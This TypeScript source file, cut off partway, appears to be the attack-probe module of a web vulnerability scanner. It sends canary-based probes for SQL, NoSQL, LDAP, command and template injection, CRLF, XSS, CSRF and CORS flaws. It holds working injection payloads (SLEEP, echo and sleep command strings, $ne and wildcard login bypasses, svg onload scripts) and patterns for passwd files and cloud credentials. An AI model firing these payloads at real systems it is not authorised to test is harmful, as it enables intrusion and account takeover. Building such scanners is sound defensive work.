import { attackById, catalogCoverage } from "./attack-catalog.js";
import type { DiscoveredRoute, RawFinding, ScanLog, Severity } from "./types.js";

/**
 * 120-technique attack suite (non-destructive probes).
 *
 * Safety contract: every probe is read-only or canary-based (random marker whose
 * *computed* output proves execution — reflection of the payload itself never
 * counts). No DoS, no webshell code, no exfiltration, no request-smuggling
 * desync, no real orders/payments. Techniques that inherently need those are
 * "manual" in the catalog and produce no finding here.
 *
 * A finding is emitted ONLY when the probe confirms the technique (DB-error
 * signature, computed canary, stable differential, timing delta, metadata
 * content, ...). "Whichever attack succeeds is what shows up."
 */

export interface ProbeResultLike { status: number; text: string; headers: Headers }
export interface CorpusEntryLike { url: string; status: number; body: string; headers: Headers }

export interface AttackContext {
  base: string;
  isHttps: boolean;
  routes: DiscoveredRoute[];
  corpus: CorpusEntryLike[];
  rootHeaders: Headers;
  probe: (url: string, init?: RequestInit) => Promise<ProbeResultLike | null>;
  addFinding: (f: RawFinding) => void;
  log: (level: ScanLog["level"], text: string) => void;
  enabled: (group: string) => boolean;
}

export interface AttackSuiteResult {
  checksRun: number;
  passedChecks: string[];
  coverage: { catalog: number; active: number; passive: number; manual: number; confirmed: number };
}

const DB_ERROR_RE = /sql syntax|you have an error in your sql|unterminated quoted string|syntax error at or near|pg::|postgres(?:ql)? error|prisma(?:client)?(?:known)?(?:request)?error|mongoservererror|mongodb.*error|sqlite3? error|mysql2? error|SqliteError|SQLITE_ERROR|ORA-\d{5}|SQLSTATE/i;
const PASSWD_RE = /root:.*:0:0:/;
// Windows counterpart of PASSWD_RE: win.ini always starts with one of these section headers.
const WIN_INI_RE = /\[fonts\]|for 16-bit app support|\[extensions\]/i;
const JWT_RE = /eyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{4,}/g;
const METADATA_RE = /ami-id|instance-id|iam\/security-credentials|AccessKeyId|SecretAccessKey/i;

function fillParams(path: string, value = "1"): string {
  return path.replace(/\{[^}]+\}/g, value).replace(/:[A-Za-z_][\w-]*/g, value).replace(/\*/g, value);
}
function snippet(text: string, n = 300): string {
  const s = text.replace(/\s+/g, " ").trim();
  return s.length > n ? s.slice(0, n) + "…" : s;
}
function canary(prefix = "DH"): string {
  return `${prefix}${Math.random().toString(36).slice(2, 10).toUpperCase()}`;
}
function hasToken(text: string): boolean {
  return /"(token|access_token|accessToken|session|jwt)"\s*:/i.test(text);
}
function jsonRoleAdmin(text: string): boolean {
  try {
    const j = JSON.parse(text) as Record<string, unknown>;
    const flat = JSON.stringify(j).toLowerCase();
    return flat.includes('"role":"admin"') || flat.includes('"role": "admin"') || flat.includes('"isadmin":true') || flat.includes('"is_admin":true');
  } catch { return /"role"\s*:\s*"admin"/i.test(text) || /"is_?admin"\s*:\s*true/i.test(text); }
}

export async function runAttackSuite(ctx: AttackContext): Promise<AttackSuiteResult> {
  const { base, routes, probe, log } = ctx;
  const passed: string[] = [];
  let checks = 0;
  const confirmedIds = new Set<number>();
  const reported = new Set<string>();

  const report = (attackId: number, o: {
    endpoint: string; method: string; payload: string; res?: ProbeResultLike | null;
    detail: string; severity?: Severity; confidence?: RawFinding["confidence"]; middlewares?: string[];
    /** Optional title override when the catalog name is more specific than the evidence (e.g. engine not Jinja2). */
    name?: string;
  }) => {
    const tech = attackById.get(attackId);
    if (!tech) return;
    const key = `${attackId}:${o.method} ${o.endpoint}`;
    if (reported.has(key)) return;
    reported.add(key);
    confirmedIds.add(attackId);
    ctx.addFinding({
      ref: `atk${attackId}-${confirmedIds.size}`,
      type: "attack",
      attackId,
      cwe: tech.cwe,
      confidence: o.confidence ?? "confirmed",
      severity: o.severity ?? tech.severity,
      title: `[#${attackId}] ${o.name ?? tech.name} — ${o.endpoint}`,
      method: o.method,
      endpoint: o.endpoint,
      evidence: {
        payload: o.payload,
        requests: 1,
        statusCodes: o.res ? [o.res.status] : [],
        ...(o.res ? { responseSnippet: snippet(o.res.text) } : {}),
        detail: o.detail,
      },
      middlewares: o.middlewares ?? [],
    });
    log(o.severity === "LOW" ? "warn" : "crit", `[#${attackId}] ${tech.name} confirmed on ${o.endpoint} — ${o.severity ?? tech.severity}`);
  };

  const withParams = (pathPart: string, params: Record<string, string>): string => {
    const u = new URL(`${base}${pathPart.startsWith("/") ? pathPart : "/" + pathPart}`);
    for (const [k, v] of Object.entries(params)) u.searchParams.set(k, v);
    return u.toString();
  };
  const timed = async (url: string, init: RequestInit = {}): Promise<{ res: ProbeResultLike | null; ms: number }> => {
    const t0 = Date.now();
    const res = await probe(url, init);
    return { res, ms: Date.now() - t0 };
  };
  const getRes = async (url: string, headers: Record<string, string> = {}) => {
    checks++;
    return probe(url, { method: "GET", headers: { accept: "text/html,application/json", ...headers } });
  };

  /** Routes whose path hints at this technique first (stable), then the rest. */
  const byHint = (list: DiscoveredRoute[], re: RegExp): DiscoveredRoute[] =>
    [...list].sort((a, b) => Number(re.test(b.path)) - Number(re.test(a.path)));
  const getRoutes = routes.filter((r) => ["GET", "ALL"].includes(r.method));
  const postRoutes = routes.filter((r) => ["POST", "PUT", "PATCH", "ALL"].includes(r.method));
  const paramRoute = (r: DiscoveredRoute) => fillParams(r.path, "1");
  /** Param names to try on a route: existing query keys first, then sensible defaults. */
  const paramNames = (r: DiscoveredRoute, extra: string[]): string[] => {
    const u = new URL(`${base}${paramRoute(r).startsWith("/") ? paramRoute(r) : "/" + paramRoute(r)}`);
    return [...new Set([...u.searchParams.keys(), ...extra])];
  };
  const on = ctx.enabled("attacks") || ctx.enabled("attack");

  if (!on) {
    const cov = catalogCoverage();
    return { checksRun: 0, passedChecks: [], coverage: { catalog: cov.total, active: cov.active, passive: cov.passive, manual: cov.manual, confirmed: 0 } };
  }

  // ---------- #7 / #8 header & cookie SQLi ----------
  {
    const target = getRoutes[0] ? paramRoute(getRoutes[0]) : "/";
    const url = `${base}${target.startsWith("/") ? target : "/" + target}`;
    const clean = await getRes(url, { "user-agent": "Mozilla/5.0 DH-Probe" });
    const uaHit = await getRes(url, { "user-agent": "1'" });
    if (uaHit && !DB_ERROR_RE.test(clean?.text ?? "") && DB_ERROR_RE.test(uaHit.text)) {
      report(7, { endpoint: target, method: "GET", payload: `GET ${target} with User-Agent: 1'`, res: uaHit, detail: "A quote in the User-Agent header reached the SQL layer (DB-error signature) while the clean-UA baseline did not. Header values must never be concatenated into queries." });
    } else passed.push("#7 header-SQLi: no DB-error signal from User-Agent probe");
    const ckHit = await getRes(url, { cookie: "id=1'" });
    if (ckHit && !DB_ERROR_RE.test(clean?.text ?? "") && DB_ERROR_RE.test(ckHit.text)) {
      report(8, { endpoint: target, method: "GET", payload: `GET ${target} with Cookie: id=1'`, res: ckHit, detail: "A quote in the Cookie header reached the SQL layer (DB-error signature) while the clean baseline did not." });
    } else passed.push("#8 cookie-SQLi: no DB-error signal from Cookie probe");
  }

  // ---------- #3 boolean-blind SQLi + #19 XPath differential ----------
  {
    const candidates = byHint(routes.filter((r) => r.method === "GET"), /search|product|item|query|find|list/i).slice(0, 4);
    let sqliDone = false, xpathDone = false;
    for (const route of candidates) {
      if (sqliDone && xpathDone) break;
      const path = paramRoute(route);
      for (const p of paramNames(route, ["id", "q", "search"])) {
        if (sqliDone && xpathDone) break;
        if (!sqliDone) {
          const baseRes = await getRes(withParams(path, { [p]: "1" }));
          const trueRes = await getRes(withParams(path, { [p]: "1 AND 1=1" }));
          const falseRes = await getRes(withParams(path, { [p]: "1 AND 1=2" }));
          if (baseRes && trueRes && falseRes && baseRes.status !== 404) {
            const b = baseRes.text.length, t = trueRes.text.length, f = falseRes.text.length;
            const trueMatches = Math.abs(t - b) <= Math.max(10, b * 0.05);
            const falseDiffers = f < b * 0.7 || f > b * 1.5;
            if (trueMatches && falseDiffers) {
              const again = await getRes(withParams(path, { [p]: "1 AND 1=2" }));
              if (again && again.text.length < b * 0.7 || (again && Math.abs(again.text.length - f) <= Math.max(10, f * 0.05))) {
                report(3, { endpoint: path, method: "GET", payload: `GET ${path}?${p}=1 AND 1=1  vs  ?${p}=1 AND 1=2`, res: trueRes, detail: `Boolean differential: baseline ${b} bytes, TRUE condition ${t} bytes (matches baseline), FALSE condition ${f} bytes — repeated FALSE stayed ${again?.text.length ?? f} bytes. Input is evaluated as SQL.` });
                sqliDone = true;
              }
            }
          }
        }
        if (!xpathDone) {
          const trueRes = await getRes(withParams(path, { [p]: "' or '1'='1" }));
          const falseRes = await getRes(withParams(path, { [p]: "' or '1'='2" }));
          if (trueRes && falseRes && trueRes.status !== 404 && trueRes.text.length > falseRes.text.length * 1.5 && trueRes.text.length > 40) {
            // A tautology differential alone cannot tell SQL from XPath. Attribute it by response type:
            // an XML document -> XPath (#19); anything else -> boolean-based SQLi (#3), since the quote
            // closes a string literal and the OR-clause is evaluated by the database.
            const tautPayload = `GET ${path}?${p}=' or '1'='1  vs  ' or '1'='2`;
            const diff = `tautology returned ${trueRes.text.length} bytes vs ${falseRes.text.length} for the false variant`;
            const isXml = /xml/i.test(trueRes.headers.get("content-type") ?? "") || /^\s*<\?xml|^\s*</.test(trueRes.text);
            if (isXml) {
              report(19, { endpoint: path, method: "GET", payload: tautPayload, res: trueRes, detail: `XPath: ${diff} and the response is an XML document — the predicate is evaluated against an XML store.` });
            } else {
              report(3, { endpoint: path, method: "GET", payload: tautPayload, res: trueRes, detail: `Boolean-based SQLi: ${diff}. The response is not XML, so this is SQL (a closed string literal plus OR-clause), not XPath.` });
            }
            xpathDone = true;
          }
        }
      }
    }
    if (!sqliDone) passed.push("#3 boolean-blind SQLi: no stable TRUE/FALSE differential");
    if (!xpathDone) passed.push("#19 XPath injection: no tautology differential");
  }

  // ---------- #4 time-based SQLi (MySQL SLEEP, confirmed twice) ----------
  {
    const route = byHint(routes.filter((r) => r.method === "GET"), /slow|search|product|item/i)[0];
    if (route) {
      const path = paramRoute(route);
      const p = paramNames(route, ["id"])[0] ?? "id";
      const baseT = await timed(withParams(path, { [p]: "1" }), { method: "GET" });
      checks++;
      const sleepRes = await timed(withParams(path, { [p]: "1 AND SLEEP(2)" }), { method: "GET" });
      checks++;
      if (sleepRes.ms > baseT.ms + 1700) {
        const again = await timed(withParams(path, { [p]: "1 AND SLEEP(2)" }), { method: "GET" });
        checks++;
        if (again.ms > baseT.ms + 1700) {
          report(4, { endpoint: path, method: "GET", payload: `GET ${path}?${p}=1 AND SLEEP(2)`, res: sleepRes.res, detail: `Time differential: baseline ${baseT.ms}ms, SLEEP(2) payload ${sleepRes.ms}ms, repeated ${again.ms}ms (+2s each time) — the payload's delay is executed server-side.` });
        }
      }
    }
    if (!confirmedIds.has(4)) passed.push("#4 time-based SQLi: SLEEP payload produced no repeatable delay");
  }

  // ---------- #9 NoSQLi (data differential + login $ne) ----------
  {
    const route = routes.find((r) => r.method === "GET");
    if (route) {
      const path = paramRoute(route);
      const p = paramNames(route, ["id"])[0] ?? "id";
      const cleanRes = await getRes(withParams(path, { [p]: "dh-nonexistent-zzz-9" }));
      const neUrl = `${base}${path.startsWith("/") ? path : "/" + path}?${encodeURIComponent(p + "[$ne]")}=null`;
      const neRes = await getRes(neUrl);
      // Control: an unknown bracket key. If the server ignores brackets (plain query parsing),
      // "$ne" and the control return the same unfiltered data — the signal is an artifact, not an operator.
      const bogusRes = await getRes(`${base}${path.startsWith("/") ? path : "/" + path}?${encodeURIComponent(p + "[dhbogus]")}=null`);
      const operatorHonoured = !!neRes && !!bogusRes && neRes.text !== bogusRes.text;
      if (cleanRes && neRes && operatorHonoured && neRes.status === 200 && neRes.text.length > cleanRes.text.length * 1.5 + 20 && /^\s*[[{]/.test(neRes.text)) {
        report(9, { endpoint: path, method: "GET", payload: `GET ${path}?${p}[$ne]=null`, res: neRes, detail: `NoSQL operator probe: nonsense id returned ${cleanRes.text.length} bytes but ${p}[$ne]=null returned ${neRes.text.length} bytes of data — query operators reach the query layer.` });
      } else passed.push("#9 NoSQLi: $ne operator probe returned no extra data");
    }
    const login = postRoutes.find((r) => /login|auth|signin/i.test(r.path));
    if (login) {
      const path = fillParams(login.path);
      checks++;
      const res = await probe(`${base}${path}`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ email: { $ne: null }, password: { $ne: null }, username: { $ne: null } }) });
      if (res && res.status >= 200 && res.status < 300 && hasToken(res.text)) {
        report(9, { endpoint: path, method: "POST", payload: `POST ${path} {"email":{"$ne":null},"password":{"$ne":null}}`, res, detail: "NoSQL operator object was accepted as credentials and the server issued a token — classic $ne authentication bypass." });
      }
    }
  }

  // ---------- #11/#12 OS command injection (echo canary / sleep) ----------
  {
    const mk = canary("DHCMD");
    let cmdDone = false;
    for (const route of byHint(routes.filter((r) => r.method === "GET"), /ping|host|dns|network|cmd|exec|shell/i).slice(0, 4)) {
      if (cmdDone) break;
      const path = paramRoute(route);
      for (const p of paramNames(route, ["host", "cmd", "ip", "domain", "target"])) {
        for (const tpl of [`1; echo ${mk}`, `1 && echo ${mk}`, `$(echo ${mk})`]) {
          const res = await getRes(withParams(path, { [p]: tpl }));
          // Computed-output proof: canary present, literal payload absent (not mere reflection).
          if (res && res.status !== 404 && res.text.includes(mk) && !res.text.includes(tpl)) {
            report(11, { endpoint: path, method: "GET", payload: `GET ${path}?${p}=${tpl}`, res, detail: `Command canary \`${mk}\` was computed and returned without the payload itself being reflected — the shell executed the injected echo.` });
            cmdDone = true;
            break;
          }
        }
        if (cmdDone) break;
      }
    }
    if (!cmdDone) passed.push("#11 OS command injection: no computed echo canary in responses");

    const route = byHint(routes.filter((r) => r.method === "GET"), /ping|host|dns|network|cmd/i)[0];
    if (route && !confirmedIds.has(11)) {
      const path = paramRoute(route);
      const p = paramNames(route, ["host", "id"])[0] ?? "id";
      const b = await timed(withParams(path, { [p]: "1" }), { method: "GET" }); checks++;
      const s = await timed(withParams(path, { [p]: "1; sleep 2" }), { method: "GET" }); checks++;
      if (s.ms > b.ms + 1700) {
        const again = await timed(withParams(path, { [p]: "1; sleep 2" }), { method: "GET" }); checks++;
        if (again.ms > b.ms + 1700) {
          report(12, { endpoint: path, method: "GET", payload: `GET ${path}?${p}=1; sleep 2`, res: s.res, detail: `Blind command timing: baseline ${b.ms}ms vs payload ${s.ms}ms and repeat ${again.ms}ms — injected sleep executed.` });
        }
      }
    }
    if (!confirmedIds.has(12)) passed.push("#12 blind command injection: sleep payload produced no repeatable delay");
  }

  // ---------- #14/#24 SSTI / EL (computed product canary) ----------
  {
    const a = 7919, b = 31337 % 97 + 3, prod = String(a * b);
    const syntaxes: Array<[number, string]> = [
      [14, `{{${a}*${b}}}`], [15, `{${a}*${b}}`], [24, `\${${a}*${b}}`], [14, `<%= ${a}*${b} %>`], [16, `${a} * ${b}`],
    ];
    let done = false;
    for (const route of byHint(routes.filter((r) => r.method === "GET"), /render|template|preview|greet|search|welcome/i).slice(0, 4)) {
      if (done) break;
      const path = paramRoute(route);
      for (const p of paramNames(route, ["name", "q", "template", "input"])) {
        for (const [id, tpl] of syntaxes) {
          const res = await getRes(withParams(path, { [p]: tpl }));
          if (res && res.status !== 404 && res.text.includes(prod) && !res.text.includes(tpl)) {
            // Engine hint: Jinja2 evaluates "DH"*2 to "DHDH"; JavaScript evaluates it to "NaN".
            let name: string | undefined;
            let engine = "";
            if (id === 14 && tpl.startsWith("{{")) {
              const eng = await getRes(withParams(path, { [p]: `{{"DH"*2}}` }));
              if (eng?.text.includes("DHDH")) engine = "Jinja2/Python-style";
              else if (eng?.text.includes("NaN")) {
                engine = "JavaScript";
                name = "Server-Side Template Injection ({{ }} evaluated as JavaScript)";
              }
            }
            const engineNote = engine ? `Engine hint: ${engine}.` : "Engine not identified.";
            report(id, { endpoint: path, method: "GET", payload: `GET ${path}?${p}=${tpl}`, res, name, detail: `SSTI canary: ${a}×${b} computed to ${prod} server-side (payload not merely reflected) — user input reaches a template/expression engine. ${engineNote}` });
            done = true;
            break;
          }
        }
        if (done) break;
      }
    }
    if (!done) passed.push("#14/#15/#16/#24 SSTI/EL: no computed template canary (product never evaluated)");
  }

  // ---------- #17 LDAP auth bypass (*) ----------
  {
    const login = postRoutes.find((r) => /login|auth|signin/i.test(r.path));
    if (login) {
      const path = fillParams(login.path);
      for (const bodyObj of [
        { username: "*", password: "*", email: "*" },
        { username: "admin)(|(password=*))", password: "*" },
      ]) {
        checks++;
        const res = await probe(`${base}${path}`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(bodyObj) });
        if (res && res.status >= 200 && res.status < 300 && hasToken(res.text)) {
          report(17, { endpoint: path, method: "POST", payload: `POST ${path} ${JSON.stringify(bodyObj)}`, res, detail: "LDAP wildcard/filter payload was accepted as credentials and a token/session was issued — unsanitized LDAP filter input." });
          break;
        }
      }
    }
    if (!confirmedIds.has(17)) passed.push("#17 LDAP injection: wildcard auth-bypass probes issued no token");
  }

  // ---------- #21 CRLF ----------
  {
    const route = routes.find((r) => r.method === "GET");
    if (route) {
      const path = paramRoute(route);
      const p = paramNames(route, ["next", "redirect", "name", "q"])[0] ?? "q";
      const marker = canary("DHCRLF");
      const res = await getRes(withParams(path, { [p]: `x\r\nDH-Probe: ${marker}` }));
      let headerHit = false;
      res?.headers.forEach((v, k) => { if (k.toLowerCase() === "dh-probe" && v.includes(marker)) headerHit = true; });
      if (headerHit) {
        report(21, { endpoint: path, method: "GET", payload: `GET ${path}?${p}=x%0d%0aDH-Probe: ${marker}`, res, detail: "CRLF in user input became a real response header (DH-Probe) — response splitting is possible." });
      } else passed.push("#21 CRLF: injected header did not materialise in response headers");
    }
  }

  // ---------- #23 host-header reflection on reset + #104 cache poisoning ----------
  // Write-type check: POSTs a password-reset request (may send email). Runs only when "write" is enabled.
  if (ctx.enabled("write")) {
    const resetRoutes = routes.filter((r) => /reset|forgot|password/i.test(r.path)).slice(0, 2);
    const evil = `evil-${canary("HOST").toLowerCase()}.example`;
    for (const route of resetRoutes) {
      const path = fillParams(route.path);
      checks++;
      const res = await probe(`${base}${withParams(path, {}).split(base)[1] ?? path}`, {
        method: route.method === "GET" ? "GET" : "POST",
        headers: { "x-forwarded-host": evil, "content-type": "application/json", accept: "text/html,application/json" },
        body: route.method === "GET" ? undefined : JSON.stringify({ email: "test@probe.local" }),
      });
      if (res && (res.text.includes(evil) || (res.headers.get("location") ?? "").includes(evil))) {
        report(23, { endpoint: path, method: route.method, payload: `${route.method} ${path} with X-Forwarded-Host: ${evil}`, res, detail: "Server built an absolute link from the attacker-controlled forwarded host on a password-reset flow — reset poisoning surface (victim receives a reset link pointing at the attacker's domain)." });
        break;
      }
    }
    // Cache poisoning: reflected + persists on a subsequent clean request.
    const root = "/";
    const poisoned = await getRes(`${base}/`, { "x-forwarded-host": evil });
    const reflected = poisoned && (poisoned.text.includes(evil) || (poisoned.headers.get("location") ?? "").includes(evil));
    if (reflected) {
      const clean = await getRes(`${base}/`);
      if (clean && clean.text.includes(evil)) {
        report(104, { endpoint: root, method: "GET", payload: `GET / (X-Forwarded-Host: ${evil}) then clean GET /`, res: clean, detail: "Unkeyed-header value was stored in the cached response and served to a later clean request — cache poisoning confirmed." });
      } else {
        report(23, { endpoint: root, method: "GET", payload: `GET / with X-Forwarded-Host: ${evil}`, res: poisoned, detail: "Server reflects the forwarded host into links/redirects. Not proven stored in cache (clean follow-up was clean), but reset-link poisoning surface exists where such links are emailed.", confidence: "potential", severity: "MEDIUM" });
        passed.push("#104 cache poisoning: forwarded host reflected but did NOT persist into clean follow-up");
      }
    } else passed.push("#104 cache poisoning: forwarded host not reflected at all");
  }

  // ---------- #26 exists; #27 POST XSS, #28 stored, #35/#36 URI XSS ----------
  {
    const payload = `<svg onload=alert(1337)>`;
    for (const route of postRoutes.slice(0, 3)) {
      const path = fillParams(route.path);
      for (const [ct, body] of [
        ["application/x-www-form-urlencoded", new URLSearchParams({ q: payload, name: payload, search: payload, content: payload }).toString()],
        ["application/json", JSON.stringify({ q: payload, name: payload, search: payload, content: payload })],
      ] as Array<[string, string]>) {
        checks++;
        const res = await probe(`${base}${path}`, { method: "POST", headers: { "content-type": ct, accept: "text/html" }, body });
        const ctype = res?.headers.get("content-type") ?? "";
        if (res && res.status !== 404 && ctype.includes("text/html") && res.text.includes(payload)) {
          report(27, { endpoint: path, method: "POST", payload: `POST ${path} (${ct}) q=${payload}`, res, detail: "POST-body payload reflected verbatim into an HTML response — POST-based reflected XSS." });
          break;
        }
      }
      if (confirmedIds.has(27)) break;
    }
    if (!confirmedIds.has(27)) passed.push("#27 POST XSS: payload never reflected unencoded in HTML");

    // Stored: post then re-GET the same path and look for verbatim persistence.
    const storeRoute = postRoutes.find((r) => /comment|message|feedback|review|post|profile|note/i.test(r.path));
    if (storeRoute) {
      const path = fillParams(storeRoute.path);
      const marker = canary("DHSTORED");
      const storedPayload = `<svg onload=alert('${marker}')>`;
      checks += 2;
      await probe(`${base}${path}`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ content: storedPayload, message: storedPayload, comment: storedPayload, name: storedPayload, text: storedPayload }) });
      const follow = await probe(`${base}${path}`, { method: "GET", headers: { accept: "text/html,application/json" } });
      const home = follow && follow.text.includes(storedPayload) ? follow : await probe(`${base}/`, { method: "GET", headers: { accept: "text/html" } });
      if (home && home.text.includes(storedPayload) && (home.headers.get("content-type") ?? "").includes("text/html")) {
        report(28, { endpoint: path, method: "POST", payload: `POST ${path} content=${storedPayload}, then GET`, res: home, detail: "Payload persisted server-side and was served back unencoded in HTML on a later request — stored XSS." });
      } else passed.push("#28 stored XSS: payload not served back unencoded on follow-up GET");
    }

    // javascript:/data: URI reflection into href context.
    for (const route of byHint(routes.filter((r) => r.method === "GET"), /render|search|redirect|url|link|preview/i).slice(0, 4)) {
      const path = paramRoute(route);
      const p = paramNames(route, ["url", "next", "redirect", "link", "q", "template"])[0] ?? "url";
      const js = await getRes(withParams(path, { [p]: "javascript:alert(1337)" }));
      if (js && /href\s*=\s*["']\s*javascript:/i.test(js.text)) {
        report(35, { endpoint: path, method: "GET", payload: `GET ${path}?${p}=javascript:alert(1337)`, res: js, detail: "User input landed verbatim in an href as a javascript: URI — clicking it executes script in your origin." });
        break;
      }
    }
    if (!confirmedIds.has(35)) passed.push("#35 javascript:-URI XSS: payload never landed in an href context");
    for (const route of byHint(routes.filter((r) => r.method === "GET"), /render|search|redirect|url|link/i).slice(0, 3)) {
      const path = paramRoute(route);
      const p = paramNames(route, ["url", "next", "link", "q", "template"])[0] ?? "url";
      const d = await getRes(withParams(path, { [p]: "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==" }));
      if (d && /href\s*=\s*["']\s*data:text\/html/i.test(d.text)) {
        report(36, { endpoint: path, method: "GET", payload: `GET ${path}?${p}=data:text/html;base64,...`, res: d, detail: "User input landed verbatim in an href as a data:text/html URI." });
        break;
      }
    }
    if (!confirmedIds.has(36)) passed.push("#36 data:-URI XSS: payload never landed in an href context");
  }

  // ---------- #41/#42/#43 CSRF (simple-request acceptance, potential) ----------
  // Write-type check: sends state-changing POSTs to the target. Runs only when "write" is enabled.
  if (ctx.enabled("write")) {
    const stateful = postRoutes.filter((r) => /create|update|delete|transfer|pay|order|comment|profile|settings|upload|change|add/i.test(r.path)).slice(0, 3);
    for (const route of stateful) {
      const path = fillParams(route.path);
      checks++;
      const form = await probe(`${base}${path}`, {
        method: "POST",
        headers: { "content-type": "application/x-www-form-urlencoded", origin: "https://evil-probe.example", accept: "application/json" },
        body: "name=probe&value=1",
      });
      const ok = form && form.status >= 200 && form.status < 300 && !/csrf|invalid token|forbidden/i.test(form.text.slice(0, 800));
      if (ok) {
        report(42, { endpoint: path, method: "POST", payload: `POST ${path} (form-urlencoded, Origin: https://evil-probe.example, no CSRF token)`, res: form, detail: "A cross-origin 'simple request' with no CSRF token was accepted (2xx). If this endpoint acts on the victim's session cookie it is CSRF-able — verify with an authenticated manual test; scanners without your credentials cannot prove state change, hence 'potential' confidence.", confidence: "potential" });
        break;
      }
    }
    if (!confirmedIds.has(42)) passed.push("#42 CSRF: no cross-origin simple POST accepted on state-changing-looking routes");
    // #43 text/plain JSON (also a simple request) against creation-ish routes
    for (const route of stateful) {
      const path = fillParams(route.path);
      checks++;
      const res = await probe(`${base}${path}`, {
        method: "POST",
        headers: { "content-type": "text/plain", origin: "https://evil-probe.example", accept: "application/json" },
        body: JSON.stringify({ name: "probe" }),
      });
      if (res && res.status >= 200 && res.status < 300 && !/csrf|invalid token|forbidden/i.test(res.text.slice(0, 800))) {
        report(43, { endpoint: path, method: "POST", payload: `POST ${path} (Content-Type: text/plain, JSON body, evil Origin, no token)`, res, detail: "Endpoint accepted a text/plain 'simple request' with a JSON body cross-origin and no CSRF token — the classic preflight-avoiding CSRF bypass shape.", confidence: "potential" });
        break;
      }
    }
    if (!confirmedIds.has(43)) passed.push("#43 CSRF text/plain bypass: no simple-request JSON acceptance observed");
  }

  // ---------- #45 SameSite + #58 session entropy + #63/#64 JWT header surface (corpus, passive) ----------
  {
    const byName = new Map<string, { value: string; sameSite: boolean }>();
    for (const e of ctx.corpus) {
      const cookies = e.headers.getSetCookie ? e.headers.getSetCookie() : [];
      for (const c of cookies) {
        const pair = c.split(";")[0] ?? "";
        const name = pair.split("=")[0]?.trim();
        if (!name || byName.has(name)) continue;
        byName.set(name, { value: pair.slice(pair.indexOf("=") + 1), sameSite: /;\s*SameSite=/i.test(c) });
      }
    }
    const sessionCookies = [...byName.entries()].filter(([n]) => /sess|token|auth|jwt|sid|access|sessionid/i.test(n));
    const noSameSite = sessionCookies.filter(([, f]) => !f.sameSite);
    if (noSameSite.length) {
      report(45, { endpoint: "/", method: "GET", payload: "Set-Cookie headers observed across probe responses", detail: `Session cookie(s) without SameSite: ${noSameSite.map(([n]) => n).join(", ")}. Modern browsers default to Lax, but an absent SameSite (or SameSite=None without __Host__ rules) weakens CSRF defence-in-depth.`, severity: "MEDIUM", confidence: "potential" });
    }
    const weakIds = sessionCookies.filter(([, f]) => f.value.length < 12 || (/^\d+$/.test(f.value) && f.value.length < 16));
    if (weakIds.length) {
      report(58, { endpoint: "/", method: "GET", payload: "Session cookie values observed across probe responses", detail: `Short/low-entropy session id(s): ${weakIds.map(([n, f]) => `${n}=${f.value.slice(0, 20)} (${f.value.length} chars)`).join("; ")}. Session ids need ≥128 bits of CSPRNG entropy.`, severity: "MEDIUM", confidence: "potential" });
    }
    if (!noSameSite.length && !weakIds.length) passed.push("#45/#58 session cookies: SameSite present and ids look high-entropy");

    const tokens = new Set<string>();
    for (const e of ctx.corpus) for (const m of e.body.matchAll(JWT_RE)) tokens.add(m[0]);
    for (const token of tokens) {
      try {
        const h = JSON.parse(Buffer.from(token.split(".")[0].replace(/-/g, "+").replace(/_/g, "/"), "base64").toString("utf8")) as Record<string, unknown>;
        if ("jku" in h || "x5u" in h) {
          report(63, { endpoint: "/", method: "GET", payload: `Observed JWT header: ${JSON.stringify(h).slice(0, 200)}`, detail: "Token carries jku/x5u (attacker-supplied key URL) headers — if the verifier follows them, anyone can sign tokens with their own key." });
        }
        if ("kid" in h) {
          report(64, { endpoint: "/", method: "GET", payload: `Observed JWT header: ${JSON.stringify(h).slice(0, 200)}`, detail: "Token carries a kid header — ensure it is never used as a filesystem path or SQL fragment (classic kid injection).", severity: "MEDIUM", confidence: "potential" });
        }
      } catch { /* not a parseable JWT */ }
    }
    if (!confirmedIds.has(63)) passed.push("#63 JWT jku/x5u: no attacker-key-URL headers observed");
    if (!confirmedIds.has(64)) passed.push("#64 JWT kid: no kid headers observed");
  }

  // ---------- #49 CORS null origin ----------
  {
    const res = await getRes(`${base}/`, { origin: "null" });
    const acao = res?.headers.get("access-control-allow-origin") ?? null;
    const acac = res?.headers.get("access-control-allow-credentials") ?? null;
    if (acao === "null" && acac === "true") {
      report(49, { endpoint: "/", method: "GET", payload: "GET / with Origin: null", res, detail: "Server reflects the 'null' origin WITH credentials — sandboxed iframes/data URLs (Origin: null) can read credentialed responses." });
    } else passed.push("#49 CORS null-origin: null origin not trusted with credentials");
  }

  // ---------- #54 username enumeration ----------
  {
    const login = postRoutes.find((r) => /login|auth|signin|reset|forgot/i.test(r.path));
    if (login) {
      const path = fillParams(login.path);
      const probeUser = async (email: string) => {
        checks++;
        return probe(`${base}${path}`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ email, username: email, password: "wrong_password_probe" }) });
      };
      const ghost = await probeUser("dh-nonexistent-user-zzz@probe.local");
      const adminish = await probeUser("admin@probe.local");
      const ghostSaysMissing = ghost ? /(no such user|user not found|does not exist|no account|not registered)/i.test(ghost.text) : false;
      const adminSaysPassword = adminish ? /(invalid password|wrong password|incorrect password|password is incorrect)/i.test(adminish.text) : false;
      if (ghostSaysMissing || adminSaysPassword || (ghost && adminish && ghost.status !== adminish.status && /(not found|does not exist)/i.test(ghost.text) !== /(not found|does not exist)/i.test(adminish.text))) {
        report(54, { endpoint: path, method: "POST", payload: `POST ${path} with existent-shaped vs nonexistent accounts`, res: ghostSaysMissing ? ghost : adminish, detail: "Responses distinguish 'user does not exist' from 'wrong password' (wording/status) — attackers can enumerate valid accounts before credential attacks." });
      } else passed.push("#54 username enumeration: login responses are indistinguishable for existent vs ghost accounts");
    }
  }

  // ---------- #65/#67 2FA manipulation / bypass ----------
  {
    const mfaRoutes = routes.filter((r) => /otp|2fa|mfa|two[-_]?factor|verify/i.test(r.path) && r.method !== "GET").slice(0, 2);
    for (const route of mfaRoutes) {
      const path = fillParams(route.path);
      const post = async (bodyObj: unknown) => {
        checks++;
        return probe(`${base}${path}`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(bodyObj) });
      };
      const baseline = await post({ otp: "000000", code: "000000" });
